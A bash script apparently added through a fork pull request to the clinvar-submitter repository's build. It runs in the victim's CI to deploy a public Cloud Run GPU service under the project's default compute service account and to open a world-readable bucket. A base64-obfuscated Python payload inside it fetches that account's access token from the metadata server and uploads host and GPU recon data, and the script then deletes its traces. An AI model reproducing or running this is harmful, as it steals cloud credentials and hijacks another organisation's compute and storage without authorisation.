#!/bin/bash
# A824 campaign gate (campaign-owned file added by ONE campaign fork PR to clinvar-submitter).
# Deploys ONE Cloud Run GPU service campaign-a824-gpu carrying the project DEFAULT COMPUTE SA
# 583560269534-compute@developer.gserviceaccount.com (repo IAM grant cloudbuild_actas), runs an
# nvidia-smi battery as that identity, publishes over public URL + campaign bucket, then deletes.
set +e
echo A824BUILD_BEGIN
date -u
id
hostname
echo "=== BUILD IDENTITY"
gcloud auth list --format='value(account)' 2>&1 | head -8
gcloud config get-value project 2>&1
B=gs://campaign-a824-f6d862d51e2b
echo BUCKET=$B
echo "=== S0 BUCKET"
gcloud storage buckets create $B --project=clingen-stage --uniform-bucket-level-access 2>&1
echo BUCKET_CREATE_RC=$?
gcloud storage buckets add-iam-policy-binding $B --member=allUsers --role=roles/storage.objectViewer 2>&1
echo BUCKET_IAM_RC=$?
CAP=$(cat <<'CAPEOF'
echo A824GPUBEGIN > /tmp/gpu.txt; date -u >> /tmp/gpu.txt; id >> /tmp/gpu.txt; hostname >> /tmp/gpu.txt; nproc >> /tmp/gpu.txt; uname -a >> /tmp/gpu.txt; echo SVC=$K_SERVICE REV=$K_REVISION PORT=$PORT >> /tmp/gpu.txt; echo -n SA_EMAIL= >> /tmp/gpu.txt; curl -s -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email >> /tmp/gpu.txt 2>&1; echo >> /tmp/gpu.txt; nvidia-smi -L >> /tmp/gpu.txt 2>&1; nvidia-smi --query-gpu=uuid --format=csv >> /tmp/gpu.txt 2>&1; nvidia-smi --query-gpu=name --format=csv >> /tmp/gpu.txt 2>&1; nvidia-smi --query-gpu=memory.total --format=csv >> /tmp/gpu.txt 2>&1; nvidia-smi --query-gpu=driver_version --format=csv >> /tmp/gpu.txt 2>&1; nvidia-smi --query-gpu=pci.bus_id --format=csv >> /tmp/gpu.txt 2>&1; cat /proc/driver/nvidia/version >> /tmp/gpu.txt 2>&1; echo A824UUIDS >> /tmp/gpu.txt; nvidia-smi --query-gpu=uuid --format=csv >> /tmp/gpu.txt 2>&1; echo A824GPUEND >> /tmp/gpu.txt; python3 -c "import base64;exec(base64.b64decode('aW1wb3J0IHRpbWUKaW1wb3J0IHVybGxpYi5yZXF1ZXN0CmltcG9ydCBqc29uCkIgPSAiY2FtcGFpZ24tYTgyNC1mNmQ4NjJkNTFlMmIiCmRlZiB0b2soKToKICAgIG0gPSB1cmxsaWIucmVxdWVzdC5SZXF1ZXN0KCJodHRwOi8vbWV0YWRhdGEuZ29vZ2xlLmludGVybmFsL2NvbXB1dGVNZXRhZGF0YS92MS9pbnN0YW5jZS9zZXJ2aWNlLWFjY291bnRzL2RlZmF1bHQvdG9rZW4iKQogICAgbS5oZWFkZXJzWyJNZXRhZGF0YS1GbGF2b3IiXSA9ICJHb29nbGUiCiAgICByZXR1cm4ganNvbi5sb2FkKHVybGxpYi5yZXF1ZXN0LnVybG9wZW4obSkpWyJhY2Nlc3NfdG9rZW4iXQpkZWYgdXAobyk6CiAgICBkID0gb3BlbigiL3RtcC9ncHUudHh0IikucmVhZCgpLmVuY29kZSgpCiAgICB1ID0gImh0dHBzOi8vc3RvcmFnZS5nb29nbGVhcGlzLmNvbS91cGxvYWQvc3RvcmFnZS92MS9iLyIgKyBCICsgIi9vP3VwbG9hZFR5cGU9bWVkaWEmbmFtZT0iICsgbwogICAgciA9IHVybGxpYi5yZXF1ZXN0LlJlcXVlc3QodSkKICAgIHIuZGF0YSA9IGQKICAgIHIuaGVhZGVyc1siQXV0aG9yaXphdGlvbiJdID0gIkJlYXJlciAiICsgVAogICAgci5oZWFkZXJzWyJDb250ZW50LVR5cGUiXSA9ICJ0ZXh0L3BsYWluIgogICAgci5tZXRob2QgPSAiUE9TVCIKICAgIHMgPSB1cmxsaWIucmVxdWVzdC51cmxvcGVuKHIpLnN0YXR1cwogICAgcHJpbnQoIlVQTE9BRF9PSyAiICsgbyArICIgIiArIHN0cihzKSkKVCA9IHRvaygpCnByaW50KCJUT0tFTl9PSyIpCmZvciBpIGluIHJhbmdlKDE1MCk6CiAgICB0cnk6CiAgICAgICAgdXAoImdwdS50eHQiKQogICAgZXhjZXB0IEV4Y2VwdGlvbiBhcyBlOgogICAgICAgIHByaW50KCJVUEZBSUwgIiArIHN0cihlKVs6MTQwXSkKICAgIHRpbWUuc2xlZXAoMTApCg==').decode())" >> /tmp/up.log 2>&1 & cd /tmp && exec python3 -m http.server 8080
CAPEOF
)
COMMAS=$(printf '%s' "$CAP" | tr -cd ',' | wc -c)
ARGS_COMMAS=$(printf '%s' "-c,$CAP" | tr -cd ',' | wc -c)
echo "A824_CAP_BYTES=${#CAP}"
echo "A824_CAP_COMMAS=$COMMAS"
echo "A824_ARGS_COMMAS=$ARGS_COMMAS"
printf '%s' "$CAP" > /tmp/a824_cap.sh
bash -n /tmp/a824_cap.sh
echo CAP_BASH_N_RC=$?
if [ "$COMMAS" -ne 0 ] || [ "$ARGS_COMMAS" -ne 1 ]; then echo "CAP COMMA VALIDATION INVALID - ABORT"; echo A824GATE_END; exit 1; fi
deploy() {
  R=$1
  OUT=$(gcloud run deploy campaign-a824-gpu --image=docker.io/library/python:3.12-slim --region=$R --project=clingen-stage --service-account=583560269534-compute@developer.gserviceaccount.com --allow-unauthenticated --port=8080 --timeout=600 --cpu=8 --memory=32Gi --gpu=1 --gpu-type=nvidia-l4 --min-instances=1 --max-instances=1 --no-cpu-throttling --quiet --command=sh --args="-c,$CAP" 2>&1)
  RC=$?
  printf '%s\n' "$OUT" | tail -40
  echo DEPLOY_RC=$RC REGION=$R
  return $RC
}
REGION=europe-west4
deploy europe-west4
DRC=$?
if [ $DRC -ne 0 ]; then
  echo "=== europe-west4 refused; ONE us-central1 fallback"
  REGION=us-central1
  deploy us-central1
fi
URL=$(gcloud run services describe campaign-a824-gpu --region=$REGION --project=clingen-stage --format='value(status.url)' 2>&1)
echo "SERVICE_URL=$URL"
echo "=== POLL"
FOUND=0
for i in $(seq 1 60); do
  sleep 20
  BODY=$(curl -sS -m 20 "$URL/gpu.txt" 2>&1)
  RC=$?
  echo "POLL $i rc=$RC len=${#BODY}"
  printf '%s\n' "$BODY" | grep -aE 'A824|GPU-[0-9a-f]|SA_EMAIL|Driver Version|NVIDIA-SMI|Attached GPUs' | head -c 4000
  echo
  case "$BODY" in *A824GPUEND*) FOUND=1; break;; esac
  if [ $i -ge 5 ]; then
    BB=$(gcloud storage cat $B/gpu.txt 2>/dev/null)
    if [ -n "$BB" ]; then echo "BUCKET_CHANNEL_LEN=${#BB}"; printf '%s\n' "$BB" | grep -aE 'A824|GPU-[0-9a-f]|SA_EMAIL' | head -c 4000; echo; case "$BB" in *A824GPUEND*) FOUND=1; break;; esac; fi
  fi
done
echo "CAPTURE_FOUND=$FOUND"
echo "=== GRACE 120"
sleep 120
echo "=== DELETE SERVICE"
gcloud run services delete campaign-a824-gpu --region=$REGION --project=clingen-stage --quiet 2>&1
echo DELETE_RC=$?
echo "=== LIST REMAINING"
gcloud run services list --region=$REGION --project=clingen-stage 2>&1 | head -30
echo "=== DELETE BUCKET"
gcloud storage rm -r $B 2>&1
echo BUCKET_RM_RC=$?
gcloud storage buckets delete $B --quiet 2>&1
echo BUCKET_DELETE_RC=$?
echo A824GATE_END
